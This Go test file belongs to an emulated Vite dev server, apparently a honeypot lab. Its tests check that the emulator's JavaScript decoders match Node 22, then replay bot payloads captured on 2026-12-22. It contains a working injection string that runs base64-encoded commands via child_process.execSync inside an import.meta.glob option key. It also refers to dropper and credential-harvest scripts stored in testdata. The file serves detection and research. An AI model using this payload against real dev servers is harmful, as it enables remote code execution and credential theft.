package vite

import (
	"encoding/base64"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

// evalKey evaluates expr as a computed glob option key, in evalValue's scope or in a Function's body.
func evalKey(t *testing.T, h *labHost, expr string, inFunction bool) (string, error) {
	t.Helper()
	src := "{[" + expr + "]: 1}"
	if inFunction {
		src = "{[Function`return " + expr + "```]: 1}"
	}
	ev := &evaluator{h: h, sink: "glob"}
	v, err := ev.evalOptions(src)
	if err != nil {
		return "", err
	}
	keys, _ := enumerate(v)
	if len(keys) != 1 {
		t.Fatalf("%s: keys %q", expr, keys)
	}
	return keys[0], nil
}

// The decoders payloads wrap their commands in work as in Node 22, in both scopes.
func TestDecoders(t *testing.T) {
	h := newLab(t)
	for _, c := range []struct{ expr, want string }{
		{`Buffer.from('aWQ=','base64').toString()`, "id"},
		{`Buffer.from('aWQ','base64').toString()`, "id"},
		{`Buffer.from('aWQ=bm9w','base64').toString()`, "id"}, // decoding stops at '='
		{`Buffer.from('a.W*Q','base64').toString()`, "id"},    // characters outside the alphabet are skipped
		{`Buffer.from('aWQ_','base64').toString('hex')`, "69643f"},
		{`Buffer.from('aWQ_','base64url').toString('base64')`, "aWQ/"},
		{`Buffer.from('6964zz69','hex').toString()`, "id"}, // hex stops at the first bad pair
		{`Buffer.from('696','hex').toString()`, "i"},
		{`Buffer.from([105, 100, 361]).toString()`, "idi"}, // byte values modulo 256
		{`Buffer.from('id').toString('base64')`, "aWQ="},
		{`Buffer.from('id', 'UTF-8').toString('base64url')`, "aWQ"},
		{`Buffer.from('h\u00e9','latin1').toString('hex')`, "68e9"},
		{`Buffer.from('id','utf16le').toString('hex')`, "69006400"},
		{`Buffer.from('69006400','hex').toString('ucs2')`, "id"},
		{`Buffer.from('xidx').toString('utf8', 1, 3)`, "id"},
		{`Buffer.from('id').toString(undefined, 5)`, ""},
		{`Buffer.from(Buffer.from('id')).toString()`, "id"},
		{`Buffer.from('id', 1).toString()`, "id"}, // an encoding that is not a string is utf8
		{`Buffer.isBuffer(Buffer.from('a'))`, "true"},
		{`globalThis.Buffer.from('aWQ=', 'base64').toString()`, "id"},
		{`atob('aWQ=')`, "id"},
		{`atob(' aW Q= ')`, "id"},
		{`atob('aWQ')`, "id"},
		{`btoa('id')`, "aWQ="},
		{`btoa(atob('aWQ='))`, "aWQ="},
		{`String.fromCharCode(105, 100)`, "id"},
		{`String.fromCharCode(65641, '100')`, "id"},
		{`String.fromCharCode(...[105, 100])`, "id"},
		{`String.fromCharCode()`, ""},
		{`String(1 + 1)`, "2"},
	} {
		for _, inFn := range []bool{false, true} {
			if got, err := evalKey(t, h, c.expr, inFn); err != nil || got != c.want {
				t.Errorf("%s (in a Function: %v): %q %v, want %q", c.expr, inFn, got, err, c.want)
			}
		}
	}
	// escapes in a string literal: evalValue's scope only (a Function's template cooks them first)
	for expr, want := range map[string]string{`Buffer.from('aW\nQ\t=','base64').toString()`: "id", `atob('aW\nQ=')`: "id"} {
		if got, err := evalKey(t, h, expr, false); err != nil || got != want {
			t.Errorf("%s: %q %v, want %q", expr, got, err, want)
		}
	}
	for _, c := range []struct{ expr, err string }{
		{`atob('a')`, "InvalidCharacterError: The string to be decoded is not correctly encoded."},
		{`atob('aW-Q')`, errInvalidChar},
		{`atob('aW=Q')`, errInvalidChar},
		{`atob('aWQ==')`, errInvalidChar},
		{`atob()`, `TypeError [ERR_MISSING_ARGS]: The "input" argument must be specified`},
		{`btoa('\u0101')`, errInvalidChar},
		{`Buffer.from(1)`, "Received type number (1)"},
		{`Buffer.from()`, "Received undefined"},
		{`Buffer.from('a', 'nope')`, "Unknown encoding: nope"},
		{`Buffer.from('a').toString('nope')`, "Unknown encoding: nope"},
		{`Buffer('a')`, "Buffer()"},
		{`process.getBuiltinModule('child_process').execSync(Buffer.from('id'))`, `The "command" argument must be of type string. Received an instance of Buffer`},
	} {
		inFns := []bool{false, true}
		if strings.HasPrefix(c.expr, "process") { // evalValue shadows process
			inFns = []bool{true}
		}
		for _, inFn := range inFns {
			if got, err := evalKey(t, h, c.expr, inFn); err == nil || !strings.Contains(err.Error(), c.err) {
				t.Errorf("%s (in a Function: %v): %q %v, want %q", c.expr, inFn, got, err, c.err)
			}
		}
	}
	// eval and nesting past the size bound are still not followed
	expr := "'a'"
	for range 30 {
		expr = "Buffer.from(" + expr + ").toString('hex')"
	}
	for _, e := range []string{expr, "eval('1')"} {
		if _, err := evalKey(t, h, e, true); err == nil {
			t.Errorf("%.40s: want an error", e)
		}
	}
}

// The bot of 2026-12-22 sent each command base64 in Buffer.from, which a real dev server runs:
// literal canary, id, a dropper, three credential harvests (testdata/payloads-20261222; the
// dropper's implant addresses are documentation ones). Each reaches child_process.execSync decoded.
func TestBase64Payloads(t *testing.T) {
	h := newLab(t)
	var st State
	for _, name := range []string{"id", "dropper.sh", "harvest1.sh", "harvest2.sh", "harvest3.sh"} {
		cmd := "id"
		if name != "id" {
			b, err := os.ReadFile(filepath.Join("testdata", "payloads-20261222", name))
			if err != nil {
				t.Fatal(err)
			}
			cmd = string(b)
		}
		r := get(h, &st, breakout("import.meta.glob('./*',{[Function`return globalThis.process.getBuiltinModule('child_process').execSync(Buffer.from('"+
			base64.StdEncoding.EncodeToString([]byte(cmd))+"','base64').toString()).toString()```]:1})"))
		if len(r.Calls) == 0 || r.Calls[0].API != "child_process.execSync" || r.Calls[0].Arg != cmd {
			t.Errorf("%s: calls %+v", name, r.Calls)
		}
		if name == "id" && (message(r) != `Unknown glob option \"uid=1000(ubuntu) gid=1000(ubuntu) groups=1000(ubuntu)\n\"` || r.Class != "command") {
			t.Errorf("id: %q %s", message(r), r.Class)
		}
	}
}
